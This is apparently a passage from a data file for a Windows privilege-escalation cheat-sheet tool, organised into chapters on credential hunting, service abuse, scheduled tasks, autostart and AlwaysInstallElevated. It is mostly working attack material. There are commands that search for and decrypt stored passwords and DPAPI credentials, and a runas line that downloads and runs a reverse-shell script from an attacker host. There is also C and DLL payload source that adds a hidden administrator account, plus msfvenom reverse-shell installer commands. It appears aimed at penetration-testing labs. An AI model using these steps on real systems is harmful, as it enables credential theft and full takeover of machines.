gci C:\\ -Recurse -File -EA Silent | ?{$_.FullName -notmatch "\\\\Windows\\\\|\\\\Program Files"} | ?{$_.Name -match "password|passwd|credential|secret|config|backup|unattend|sysprep|\\.kdbx$|\\.env$"} | select FullName

# 4. Find small text files (<500KB) whose CONTENT contains password/secret/...
gci C:\\ -Recurse -File -EA Silent | ?{$_.FullName -notmatch "\\\\Windows\\\\|\\\\Program Files" -and $_.Length -lt 500KB -and $_.Extension -match "\\.(txt|ini|xml|conf|config|json|yaml|yml|ps1|bat|cmd|log|env|csv|php|asp|aspx)$"} | sls "password|passwd|credential|secret|connectionstring" -List -EA Silent | select Path

# 5. Find KeePass, capture, backup, RDP, certificate and key files by extension
gci C:\\ -Recurse -File -Include *.kdbx,*.pcap,*.cap,*.bak,*.rdp,*.pfx,*.p12,*.key,*.pem -EA Silent | ?{$_.FullName -notmatch "\\\\Windows\\\\"} | select FullName
`,
                code_language: synt_powershell,
            },
            {
                title: "PowerShell history & transcripts",
                description: "PSReadLine history, script block logs and transcripts - often contain passwords.",
                code: `# 1. Read the PSReadline command history of the current user
Get-Content $env:APPDATA\\Microsoft\\Windows\\Powershell\\PSReadline\\ConsoleHost_history.txt

# 2. Alternative: get the history path from PSReadline (if non-default) and read it
(Get-PSReadlineOption).HistorySavePath
type (Get-PSReadlineOption).HistorySavePath

# 3. Export the script block log (event 4104) to a file and search it for passwords
# Note: usually requires admin rights or the Event Log Readers group
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} |  Format-List TimeCreated, Id, Message | Out-File -FilePath ".\\PS_ScriptBlock_EventLog.txt"

# 4. Search the whole C:\\ drive for PowerShell transcript files
Get-ChildItem -Path C:\\ -Include *transcript* -File -Recurse -ErrorAction SilentlyContinue
`,
                code_language: synt_powershell,
            },
            {
                title: "Alternate data streams",
                description: "Find data hidden in NTFS alternate data streams.",
                code: `# 1. Files on C:\\ with an alternate data stream
powershell -c "gci C:\\ -r -file -ea 0 2>$null|%{gi $_.FullName -Stream * -ea 0 2>$null|?{$_.Stream -ne ':$DATA'}|select FileName,PSChildName} 2>$null"

# 2. Read a stream that was found (cmd syntax: <file>:<stream>)
more < filename:adsname

# 3. Alternative for one directory (cmd): dir /r shows streams per file
dir /r

# 4. Optional: create a test file with a hidden stream, to see how ADS works
echo "Hidden data" > normalfile.txt:hiddenstream.txt

# 5. Optional: read the hidden stream of the test file back
more < normalfile.txt:hiddenstream.txt`,
                code_language: synt_powershell,
            },
            {
                title: "Saved credentials (cmdkey)",
                description: "List stored credentials and reuse them with runas /savecred.",
                code: `# 1. List stored credentials - look for privileged users (e.g. ACCESS\\Administrator)
cmdkey /list

# 2a. Run a command as the stored user - '/savecred' reuses the saved credential
# Note: replace 'ACCESS\\Administrator' with the user from step 1
# Note: host Invoke-PowerShellTcp.ps1 on port 80 and start a listener first
C:\\Windows\\System32\\runas.exe /savecred /user:ACCESS\\Administrator "C:\\Windows\\System32\\cmd.exe /c powershell IEX(New-Object Net.WebClient).DownloadString('http://{{LHOST}}:80/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress {{LHOST}} -Port {{LPORT}}"

# 2b. Alternative: decrypt the stored credentials with SharpDPAPI (your password)
.\\sharpdpapi credentials /password:"{{PASSWORD}}"`,
                code_language: synt_powershell,
            },
            {
                title: "DPAPI credential files",
                description: "Decrypt DPAPI credential files offline with the user's SID and password.",
                code_language: synt_powershell,
                code: `# Requirements:
# - The SID of the user
# - The password of the user
# - Masterkey: AppData\\Roaming\\Microsoft\\Protect\\<SID>\\<GUID>
# - Credential file: AppData\\Roaming\\Microsoft\\Credentials\\<CRED_FILE>
# Note: both are hidden (dir /a); download them, decrypt locally

# Reference (worked example):
https://0xdf.gitlab.io/2025/11/01/htb-voleur.html#

# 1. Decrypt the masterkey with the user's SID and password - copy the hex key
dpapi.py masterkey -file <MASTER_KEY_FILE> -sid <USER_SID> -password <USER_PASSWORD>

# 2. Decrypt the credential file with that key - prints the stored credentials
dpapi.py credential -file <CRED_FILE> -key <MASTERKEY_PASSWORD_HEX>

# Example (voleur.htb) - files from the home directory of 'todd.wolfe'
# 1. Decrypt the masterkey
dpapi.py masterkey -file AppData/Roaming/Microsoft/Protect/S-1-5-21-3927696377-1337352550-2781715495-1110/08949382-134f-4c63-b93c-ce52efc0aa88 -sid S-1-5-21-3927696377-1337352550-2781715495-1110 -password NightT1meP1dg3on14

# 2. Decrypt the credential file with the decrypted masterkey
dpapi.py credential -file AppData/Roaming/Microsoft/Credentials/772275FAD58525253490A9B0039791D3 -key 0xd2832547d1d5e0a01ef271ede2d299248d1cb0320061fd5355fea2907f9cf879d10c9f329c77c4fd0b9bf83a9e240ce2b8a9dfb92a0d15969ccae6f550650a83
`
            },
            {
                title: "Registry passwords",
                description: "Credentials in the registry: VNC, autologon, SNMP, PuTTY, 'password'.",
                code: `# 1. Read the weakly encrypted VNC password - decrypt it offline
reg query "HKCU\\Software\\ORL\\WinVNC3\\Password"

# 2. Read the Winlogon key - look for DefaultUserName/DefaultPassword (autologon)
reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\Currentversion\\Winlogon"

# 3. Read the SNMP service configuration - look for community strings
reg query "HKLM\\SYSTEM\\CurrentControlSet\\Services\\SNMP"

# 4. List saved PuTTY sessions - hostnames, usernames, proxy passwords, key paths
reg query "HKCU\\Software\\SimonTatham\\PuTTY\\Sessions"

# 5a. Search all HKLM string values for 'password' (slow, noisy)
reg query HKLM /f password /t REG_SZ /s

# 5b. Same search in HKCU (settings of the current user)
reg query HKCU /f password /t REG_SZ /s`,
                code_language: synt_powershell,
            },
            {
                title: "AD Recycle Bin",
                description: "Restore deleted AD users - they may keep rights or files.",
                code_language: synt_powershell,
                code: `# Note: needs the ActiveDirectory module and read access to deleted objects

# 1. List deleted AD objects - check description, memberOf and lastKnownParent
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *

# 2. Show one specific deleted object (example: 'todd.wolfe' from voleur.htb)
Get-ADObject -Filter "samaccountname -like 'todd.wolfe'" -IncludeDeletedObjects

# 3. Restore the deleted object, then use or reset the account
Get-ADObject -Filter "samaccountname -like 'todd.wolfe'" -IncludeDeletedObjects | Restore-ADObject          `
            },
        ]
    },
    {
        chapter: "7. Services",
        checks: [
            {
                title: "Service binary hijack",
                description: "Writable binary of a SYSTEM service: replace it and restart the service.",
                code: ``,
                command_list: [
                    {
                        "description": "Find: writable service binaries & restart rights (one-liner, works over WinRM)",
                        "command": `# Requirements:
# - Write permissions on a service executable, or on the folder that contains it
# - Rights to restart the service, or SeShutdownPrivilege to reboot

# 1. List non-Windows services: account, path, CanRestart and Writable binary
# Note: reads registry + ACLs, so it also works over WinRM / a reverse shell
$results=@(); Get-ItemProperty "registry::HKLM\\System\\CurrentControlSet\\Services\\*" | Where-Object {$_.ImagePath -and $_.ImagePath -notmatch "system32|sysWOW64"} | ForEach-Object { $svc=$_.PSChildName; $bin=($_.ImagePath -replace '"','') -split '\\s+[-/]' | Select -First 1; $bin=$bin.Trim(); $runAs=if($_.ObjectName){$_.ObjectName}else{"LocalSystem"}; $canRestart=$false; $sd=(sc.exe sdshow $svc 2>$null)|?{$_ -match '^D:'};$sd=$sd-join''; [regex]::Matches($sd,'\\(A;;([^;]*?);;;(BU|WD|AU|IU)\\)') | %{ $rights=$_.Groups[1].Value; if($rights -match 'RP' -and $rights -match 'WP'){$canRestart=$true} }; $writable=$false; if(Test-Path $bin -EA Silent){$acl=icacls $bin 2>$null|Out-String; if($acl -match 'BUILTIN\\\\Users.*(F|M|W)|Everyone.*(F|M|W)|Authenticated Users.*(F|M|W)'){$writable=$true}}; $results+=[PSCustomObject]@{Service=$svc;RunAs=$runAs;Path=$bin;CanRestart=$canRestart;Writable=$writable} }; $results | Format-Table -AutoSize; $exploitable=($results|?{$_.CanRestart -or $_.Writable}).Count; if($exploitable){"[+] $exploitable exploitable service(s) found!"}else{"[-] No exploitable services found"}

# 2. Writable = True and RunAs = LocalSystem? -> see the 'Exploit' entry`
                    },
                    {
                        "description": "Find: running services outside System32 (Get-CimInstance, needs RDP)",
                        "command": `# Note: over WinRM or a shell a non-admin gets "permission denied" - use RDP

# 1. List running services outside System32 - check each PathName with icacls
Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'} | Where-Object { $_.PathName -notlike 'C:\\Windows\\System32*' }`
                    },
                    {
                        "description": "Find: binaries of running processes (Get-Process, no extra permissions)",
                        "command": `# 1. Map non-default running processes to their .exe on disk - check each with icacls
# Note: slow; not every process is a service - confirm with sc.exe qc <SERVICENAME>
Get-Process | Select-Object -ExpandProperty ProcessName -Unique | ? { $_ -notmatch "^(svchost|csrss|wininit|services|lsass|smss|winlogon|spoolsv|dwm|dllhost|taskhostw|sihost|RuntimeBroker|explorer|ctfmon|conhost|fontdrvhost|MsMpEng|NisSrv|WmiPrvSE|System|Idle|audiodg|SearchIndexer|cmd|powershell)$" } | % { $proc=$_; $found=Get-ChildItem -Path (Get-ChildItem C:\\ -Directory | ? { $_.Name -notmatch "^(Windows|PerfLogs|\\$Recycle\\.Bin|System Volume Information)$" }).FullName -Recurse -Include "$proc.exe" -EA 0 | Select-Object -First 1; if ($found) { [PSCustomObject]@{Name=$proc; Path=$found.FullName} } }`
                    },
                    {
                        "description": "Find: modifiable service binaries (PowerUp)",
                        "command": `# 1. Load PowerUp.ps1 and list services whose binary you can modify
Set-ExecutionPolicy RemoteSigned -Scope CurrentUser
. .\\PowerUp.ps1 
Get-ModifiableServiceFile`
                    },
                    {
                        "description": "Exploit: replace the binary & restart the service",
                        "command": `# 1. Binary ACL: need F, M or W for your user/group
icacls.exe "C:\\Path\\to\\service.exe"

# 2. Save this payload as payload.c (adds local admin 'tempUserG', attacker machine)

### --- START PAYLOAD --- ###

#include <stdlib.h>

int main ()
{
  int i;
  
  i = system ("net user tempUserG DiffPword951 /add");
  i = system ("net localgroup Administrators tempUserG /add");
  i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
  
  return 0;
}
### --- END PAYLOAD --- ###

# 3. Compile the payload into a 64-bit .exe (attacker machine)
x86_64-w64-mingw32-gcc payload.c -o payload.exe

# 4. Upload payload.exe and overwrite the service binary (back up the original)
copy payload.exe "C:\\Path\\to\\service.exe"

# 5a. Restart the service - it runs your payload as SYSTEM
sc.exe stop <SERVICENAME> # net stop <SERVICENAME>
sc.exe start <SERVICENAME> # net start <SERVICENAME>

# 5b. Or reboot if the service auto-starts - requires SeShutdownPrivilege
shutdown /r /t 0

# 6. Verify that tempUserG is now a member of the local Administrators group
Get-LocalGroupMember administrators`
                    },
                ],
                code_language: synt_powershell,
            },
            {
                title: "Service binpath change",
                description: "SERVICE_CHANGE_CONFIG on a SYSTEM service: point binpath to your payload.",
                code: `# Explanation: reconfigure a SYSTEM service's binpath = run as SYSTEM
                
# 1. Download accesschk64.exe (Sysinternals) and upload it to the target
# https://learn.microsoft.com/nl-nl/sysinternals/downloads/accesschk
# or directly from: https://live.sysinternals.com/accesschk.exe

# 2. List services "Everyone" can modify (repeat for your user and groups)
accesschk64.exe -uwcv Everyone * /accepteula

# 3. Look for RW services with SERVICE_CHANGE_CONFIG, e.g.:
#    RW daclsvc
#          SERVICE_QUERY_STATUS
#          SERVICE_QUERY_CONFIG
#          ...
#          SERVICE_CHANGE_CONFIG  <--- This is crucial

# 4. Check which sc works (in PowerShell 'sc' is Set-Content - use sc.exe)
sc -h
sc.exe -h

# 5. Show the config - note BINARY_PATH_NAME (to restore) and the run-as user
sc qc <SERVICENAME>
sc.exe qc <SERVICENAME>

# Example output:
# BINARY_PATH_NAME: C:\\Program Files\\...\\daclsvc.exe

# 6a. Point binpath to your payload (the space after 'binpath=' is required)
sc config daclsvc binpath= "C:\\Temp\\revshell.exe"

# 6b. Or to a command, e.g. add your user to the local Administrators
sc config daclsvc binpath= "net localgroup administrators <CURRENTUSER> /add"

# 7. Start the service - runs as SYSTEM (a start error is normal for a command)
sc start daclsvc       
`,
                code_language: synt_powershell,
            },
            {
                title: "Unquoted service path",
                description: "Plant your payload at a writable partial path of an unquoted service path.",
                code: `# Requirements:
# - Write access to one of the folders in the unquoted service path
# - Rights to restart the service, or SeShutdownPrivilege to reboot

# Reference:
https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/UnquotedServicePath.md

# Explanation: for C:\\Program Files\\Some Folder\\Service.exe Windows tries:
# C:\\Program.exe
# C:\\Program Files\\Some.exe
# C:\\Program Files\\Some Folder\\Service.exe

# 1. Load PowerUp.ps1 and list services with an unquoted path
Set-ExecutionPolicy RemoteSigned -Scope CurrentUser
. .\\PowerUp.ps1
Get-ServiceUnquoted -Verbose

# 2. Pick one with a writable ModifiablePath, LocalSystem and CanRestart, e.g.:
# ServiceName\t: GammaService
# Path\t\t\t: C:\\Program Files\\Enterprise Apps\\Current Version\\GammaServ.exe
# ModifiablePath : @{ModifiablePath=C:\\; IdentityReference=NT AUTHORITY\\Authenticated Users;
#\t\t\t\tPermissions=System.Object[]}
# StartName\t: LocalSystem
# AbuseFunction\t: Write-ServiceBinary -Name 'GammaService' -Path <HijackPath>
# CanRestart\t: True

# For this example path, Windows tries to run:
# C:\\Program.exe
# C:\\Program Files\\Enterprise.exe
# C:\\Program Files\\Enterprise Apps\\Current.exe
# C:\\Program Files\\Enterprise Apps\\Current Version\\GammaServ.exe

# 3. Copy your payload to a partial path in a writable folder
copy shell.exe "C:\\Program Files\\Some.exe"

# 4a. Start (or restart) the vulnerable service
sc start unquotedsvc

# 4b. Or reboot the machine - requires SeShutdownPrivilege
shutdown /r /t 0`,
                code_language: synt_powershell,
            },
            {
                title: "Service DLL hijack",
                description: "Plant a DLL that a privileged process loads but cannot find, or overwrite one.",
                code: `# Requirements:
- You have privileges over an existing service DLL (write permissions)
- you can restart the service or restart the machine (or you want to wait for another user to start the app)

# Explanation:
You can replace a service DLL with a malicious one, by doing so when the service is (re)started, it will execute your malicious DLL with high-level privileges.

# 1. List installed applications - pick third-party apps/services to trace
Get-ItemProperty "HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*" | select displayname,InstallLocation
Get-ItemProperty "HKLM:\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*" | select displayname,InstallLocation

# 2. Upload nttrace.exe + nttrace.cfg (same folder) and trace the app
# Download: https://github.com/rogerorr/NtTrace/releases/tag/v1.1
nttrace.exe ../../../filezilla/INTERESTING_APP.exe > trace.txt 2>&1

# 3. Filter trace.txt for missing non-system DLLs -> trace_filtered.txt
# Note: manually, look for 'NtOpenSection' followed by 'NtQueryAttributesFile'
$k=(gp "HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs").PSObject.Properties.Value-match'\\.dll$';$sys='(?i)(^api-ms-|^ext-ms-|MPR|NETAPI32|POWRPROF|IPHLPAPI|VERSION|UxTheme|OLEACC|WINMM|NETUTILS|BCRYPT|SRVCLI|NTASN1|UMPDC|MSASN1|msimg32|CFGMGR32|PROPSYS|Secur32|WININET|WTSAPI32|USERENV|SSPICLI|CRYPTBASE|ncrypt|profapi|msftedit|apphelp|iertutil|urlmon|CRYPT32|WLDAP32|imagehlp|DPAPI|WINTRUST|SHELL32|SHLWAPI|KERNELBASE|ntdll|kernel32|user32|advapi32|ole32|gdi32|comctl32|comdlg32|rpcrt4|msvcrt|ws2_32|sechost|setupapi|clbcatq|imagehlp)\\.dll';gc .\\trace.txt|?{$l=$_;$_ -match'\\.dll'-and$_ -match'NOT_FOUND|cannot find'-and$_ -notmatch'System32|SystemResources'-and$_ -notmatch$sys-and!($k|?{$l-match"(?i)\\b$_\\b"})}|select -Unique > trace_filtered.txt

# 4. Name the DLL below after a missing one; put it in a writable search-order folder
move malicious.dll "C:\\Path\\to\\missing.dll"

# 5. Restart the service, or wait until someone starts the application
...

# 6. Verify that 'tempUserG' was created (when using the payload below)
net user

# Payload: adds local admin 'tempUserG' and disables remote UAC token filtering
### - start MALICIOUS DLL payload - ###

#include <windows.h>
 
BOOL APIENTRY DllMain(
HANDLE hModule,// Handle to DLL module
DWORD ul_reason_for_call,// Reason for calling function
LPVOID lpReserved ) // Reserved
{
    switch ( ul_reason_for_call )
    {
        case DLL_PROCESS_ATTACH: // A process is loading the DLL.
        
        int i;
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
        
        case DLL_THREAD_ATTACH: // A process is creating a new thread.
        
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
        
        case DLL_THREAD_DETACH: // A thread exits normally.
        
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
        
        case DLL_PROCESS_DETACH: // A process unloads the DLL.
        
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
    }
    return TRUE;
}

### - end MALICIOUS DLL payload - ###

# Compile the payload as a 64-bit DLL (attacker machine)
x86_64-w64-mingw32-gcc dll.cpp --shared -o output.dll

# Note: DLL search order (a writable folder earlier in this list wins):
# Reference: https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order
1. The directory from which the application loaded.
2. The system directory.
3. The 16-bit system directory.
4. The Windows directory. 
5. The current directory.
6. The directories that are listed in the PATH environment variable.`,
                code_language: synt_powershell,
            },
            {
                title: "Service registry key",
                description: "FullControl on a service registry key: set ImagePath to your executable.",
                code: `# 1. Show the ACL of the 'regsvc' service registry key
Get-Acl -Path hklm:\\System\\CurrentControlSet\\services\\regsvc | Format-List

# 2. Continue if one of your groups has FullControl (e.g. INTERACTIVE)

# 3. Upload your service exe (x.exe) and set it as the ImagePath of 'regsvc'
# Note: build x.exe from windows_service.c (add your commands) with the .sh:
# https://github.com/michel-this-mountain/pentest-resources/tree/main/general/privesc/windows/registry_service
reg add HKLM\\SYSTEM\\CurrentControlSet\\services\\regsvc /v ImagePath /t REG_EXPAND_SZ /d c:\\temp\\x.exe /f

# 4. Start the service from cmd.exe ('sc' is Set-Content in PowerShell)
# Note: tested on https://tryhackme.com/r/room/windowsprivescarena
sc start regsvc

# 5. Clean up: reset the ImagePath of the 'regsvc' key
reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\regsvc /v ImagePath /t REG_EXPAND_SZ /d "" /f`,
                code_language: synt_powershell,
            },
        ]
    },
    {
        chapter: "8. Scheduled tasks & autostart",
        checks: [
            {
                title: "Scheduled tasks",
                description: "Tasks running as a privileged user whose binary or script you can modify.",
                code: ``,
                command_list: [
                    {
                        "description": "All tasks with details (schtasks)",
                        "command": `# 1. List all tasks - check Next Run Time, Run As User and Task To Run
# Note: then check the permissions of each "Task To Run" with icacls
schtasks /query /fo LIST /v`
                    },
                    {
                        "description": "Tasks that run within the next 10 minutes",
                        "command": `# 1. Show tasks due in the next 10 min with binary, arguments and run-as user
$now=Get-Date; $window=$now.AddMinutes(10); $results=Get-ScheduledTask | Where-Object {$_.State -ne 'Disabled'} | ForEach-Object { $info=$_ | Get-ScheduledTaskInfo; if($info.NextRunTime -and $info.NextRunTime -ge $now -and $info.NextRunTime -le $window){ $bin=$_.Actions.Execute; $args=$_.Actions.Arguments; $delta=$info.NextRunTime-$now; "\`n  [!] $($_.TaskName)\`n      Runs In:     $([math]::Floor($delta.TotalMinutes))m $($delta.Seconds)s\`n      Next Run:    $($info.NextRunTime.ToString('yyyy-MM-dd HH:mm:ss'))\`n      Binary:      $(if($bin){$bin}else{'(none)'})\`n      Arguments:   $(if($args){$args}else{'(none)'})\`n      Run As:      $(if($_.Principal.UserId){$_.Principal.UserId}else{'(none)'})\`n      Run Level:   $($_.Principal.RunLevel)\`n      Task Path:   $($_.TaskPath)" }}; if($results){$results}else{Write-Host "No tasks scheduled in the next 10 minutes."}`
                    },
                    {
                        "description": "Full audit of all tasks incl. writable binaries (to file)",
                        "command": `# 1. Audit all enabled tasks (timing, ACL, signature) to .\\TaskAudit_<date>.txt
# Note: then search the file for 'WRITABLE!' (a binary you can replace)
$out=".\\TaskAudit_$(Get-Date -Format 'yyyyMMdd_HHmmss').txt"; $now=Get-Date; $cu=[System.Security.Principal.WindowsIdentity]::GetCurrent(); $cp=New-Object System.Security.Principal.WindowsPrincipal($cu); Get-ScheduledTask | Where-Object {$_.State -ne 'Disabled'} | ForEach-Object { $info=$_ | Get-ScheduledTaskInfo; $bin=$_.Actions.Execute; $fe=$bin -and (Test-Path $bin -ErrorAction SilentlyContinue); $acl=if($fe){Get-Acl $bin}else{$null}; $perms=if($acl){$acl.Access | ForEach-Object {"      - $($_.IdentityReference): $($_.FileSystemRights)"} | Out-String}else{'N/A'}; $sig=if($fe){(Get-AuthenticodeSignature $bin).SignerCertificate.Subject}else{'N/A'}; $hash=if($fe){(Get-FileHash $bin -Algorithm SHA256).Hash}else{'N/A'}; $wr=if($acl){($acl.Access | Where-Object {$_.FileSystemRights -match 'Write|FullControl|Modify' -and ($_.IdentityReference -eq $cu.Name -or $cp.IsInRole($_.IdentityReference))} | Measure-Object).Count -gt 0}else{$false}; $rd=if($info.LastRunTime){$now-$info.LastRunTime}else{$null}; $ds=if($rd){"$([math]::Floor($rd.TotalHours))h $($rd.Minutes)m $($rd.Seconds)s"}else{'N/A'}; $nr=if($info.NextRunTime){$info.NextRunTime-$now}else{$null}; $ns=if($nr -and $nr.TotalSeconds -gt 0){"in $([math]::Floor($nr.TotalDays))d $($nr.Hours)h $($nr.Minutes)m $($nr.Seconds)s"}elseif($nr){"OVERDUE by $([math]::Floor([math]::Abs($nr.TotalHours)))h $([math]::Abs($nr.Minutes))m $([math]::Abs($nr.Seconds))s"}else{'N/A'}; $desc=if($_.Description){if($_.Description.Length -gt 60){$_.Description.Substring(0,60)+'...'}else{$_.Description}}else{'(none)'}; $wt=if($wr){"[WRITABLE!]"}else{""}; $ws=if($wr){"YES - POTENTIAL PRIVESC!"}else{"No"}; "\`n  +==================================================================================+\`n  |  TASK: $($_.TaskName) $wt\`n  +==================================================================================+\`n\`n    [ GENERAL INFO ]\`n      Path:            $($_.TaskPath)\`n      State:           $($_.State)\`n      Author:          $(if($_.Author){$_.Author}else{'(none)'})\`n      Description:     $desc\`n\`n    [ EXECUTION ]\`n      Binary:          $(if($bin){$bin}else{'(none)'})\`n      Arguments:       $(if($_.Actions.Arguments){$_.Actions.Arguments}else{'(none)'})\`n      Working Dir:     $(if($_.Actions.WorkingDirectory){$_.Actions.WorkingDirectory}else{'(none)'})\`n      Run As:          $(if($_.Principal.UserId){$_.Principal.UserId}else{'(none)'})\`n      Run Level:       $($_.Principal.RunLevel)\`n\`n    [ TIMING ]\`n      Current Time:    $($now.ToString('yyyy-MM-dd HH:mm:ss'))\`n      Last Run:        $($info.LastRunTime)\`n      Running For:     $ds\`n      Next Run:        $(if($info.NextRunTime){$info.NextRunTime}else{'(not scheduled)'})\`n      Next Run In:     $ns\`n      Last Result:     $($info.LastTaskResult)\`n      Missed Runs:     $($info.NumberOfMissedRuns)\`n\`n    [ FILE SECURITY ]\`n      Owner:           $(if($acl){$acl.Owner}else{'N/A'})\`n      SHA256:          $hash\`n      Signature:       $(if($sig){$sig}else{'N/A'})\`n      Writable:        $ws\`n      Permissions:\`n$perms\`n  +----------------------------------------------------------------------------------+" } | Out-File -FilePath $out -Encoding UTF8; Write-Host "Saved: $out"`
                    },
                ],
                code_language: synt_powershell,
            },
            {
                title: "Registry autoruns",
                description: "Overwrite the executable of a registry autorun (runs at logon).",
                code: `# 1. Upload PowerUp.ps1, bypass the execution policy and load it
powershell -ep bypass
. .\\PowerUp.ps1

# 2. Run all PowerUp checks
Invoke-AllChecks

# 3. Results under 'Checking for modifiable registry autoruns and configs...'?
#    Check the file with icacls and replace it; it runs at the next logon`,
                code_language: synt_powershell,
            },
            {
                title: "Startup folder",
                description: "List startup entries and plant a payload in a writable Startup folder.",
                code: ``,
                command_list: [
                    {
                        "description": "List all startup applications (Run keys + Startup folders)",
                        "command": `# 1. List Run/RunOnce entries (HKLM + all users) and Startup folder files
# Note: check each Command path with icacls - a writable one can be replaced
if(!(Get-PSDrive HKU -ErrorAction SilentlyContinue)){New-PSDrive -Name HKU -PSProvider Registry -Root HKEY_USERS | Out-Null}; $locs=@("HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run","HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce"); Get-ChildItem HKU:\\ -ErrorAction SilentlyContinue | ForEach-Object { $locs+="HKU:\\$($_.PSChildName)\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"; $locs+="HKU:\\$($_.PSChildName)\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce" }; $locs | ForEach-Object { $loc=$_; if(Test-Path $loc){ $props=Get-ItemProperty $loc; $props.PSObject.Properties | Where-Object {$_.Name -notmatch '^PS'} | ForEach-Object { [PSCustomObject]@{Name=$_.Name; Command=$_.Value; Location=$loc} }}}; $folders=@("C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"); Get-ChildItem "C:\\Users" -Directory -ErrorAction SilentlyContinue | ForEach-Object { $folders+="$($_.FullName)\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup" }; $folders | ForEach-Object { Get-ChildItem $_ -Force -ErrorAction SilentlyContinue | Where-Object {$_.Name -ne 'desktop.ini'} | ForEach-Object { [PSCustomObject]@{Name=$_.BaseName; Command=$_.FullName; Location="Startup"} }}`
                    },
                    {
                        "description": "Plant a payload in the all-users Startup folder",
                        "command": `# 1. Check the permissions of the all-users Startup folder (need F, M or W)
icacls.exe "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"

# 2a. Copy your payload (e.g. reverse shell) into the Startup folder
copy "C:\\Path\\to\\malicious.exe" "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"

# 2b. If copy is blocked: write it base64-encoded and decode it (certutil)
certutil -encode shell.exe "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\shell.hex"
certutil -decode "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\shell.hex" "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\shell.exe"

# 3. Start a listener and wait for a privileged user to log in`
                    },
                ],
                code_language: synt_powershell,
            },
        ]
    },
    {
        chapter: "9. Permissions: AlwaysInstallElevated",
        checks: [
            {
                title: "AlwaysInstallElevated",
                description: "Set to 1 in HKLM and HKCU: install a malicious .msi as SYSTEM.",
                code: ``,
                command_list: [
                    {
                        "description": "Manual: check the registry & install a malicious .msi",
                        "command": `# Note: run the .msi only once and get the payload right - repeated runs can
# misbehave (seen on Shenzi, OffSec Proving Grounds)

# 1. Query the Installer policy in HKLM and HKCU
reg query HKLM\\Software\\Policies\\Microsoft\\Windows\\Installer
reg query HKCU\\Software\\Policies\\Microsoft\\Windows\\Installer

# 2. Vulnerable only if AlwaysInstallElevated is 0x1 in BOTH keys

# 3a. Generate a reverse shell .msi (attacker machine)
msfvenom -p windows/x64/shell_reverse_tcp LHOST={{LHOST}} LPORT={{LPORT}} -f msi -o rev-{{LPORT}}.msi

# 3b. Or an .msi that adds local admin 'rottenadmin' (attacker machine)
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi

# 4a. Upload the .msi and run it directly (verified on Shenzi, OffSec)
.\\rev-{{LPORT}}.msi # (worked on shenzi - offsec)
.\\alwe.msi

# 4b. Or install silently (/quiet = no prompts, /qn = no GUI, /i = install)
msiexec /quiet /qn /i rev-{{LPORT}}.msi
msiexec /quiet /qn /i alwe.msi`
                    },
                    {
                        "description": "Automated: detect with PowerUp",
                        "command": `# 1. Run all PowerUp checks (load PowerUp.ps1 first, see chapter 5)
Invoke-AllChecks

# 2. Results under 'Checking for AlwaysInstallElevated...' mean vulnerable:
#    create an .msi reverse shell with msfvenom (see the manual entry)`
                    },
                ],
                code_language: synt_powershell,
            },
        ]
    },
    {
        chapter: "10. Kernel exploits & WSL",
        checks: [
            {
                title: "Kernel exploits (Metasploit)",
                description: "Run a suggested local exploit from a meterpreter session.",
                code: `# Note: run in msfconsole; requires a meterpreter session on the target

# 1. Background the session (ctrl + z) and list sessions to get its ID
sessions

# 2. Load the local exploit suggester and set your session ID (replace X)
use post/multi/recon/local_exploit_suggester
set SESSION X

# 3. Run it - note the modules marked "The target appears to be vulnerable"
run

# 4. Select a suggested exploit (example: ms10_015_kitrap0d)
use exploit/windows/local/ms10_015_kitrap0d

# 5. Set the session to run the exploit through (also check LHOST/LPORT)
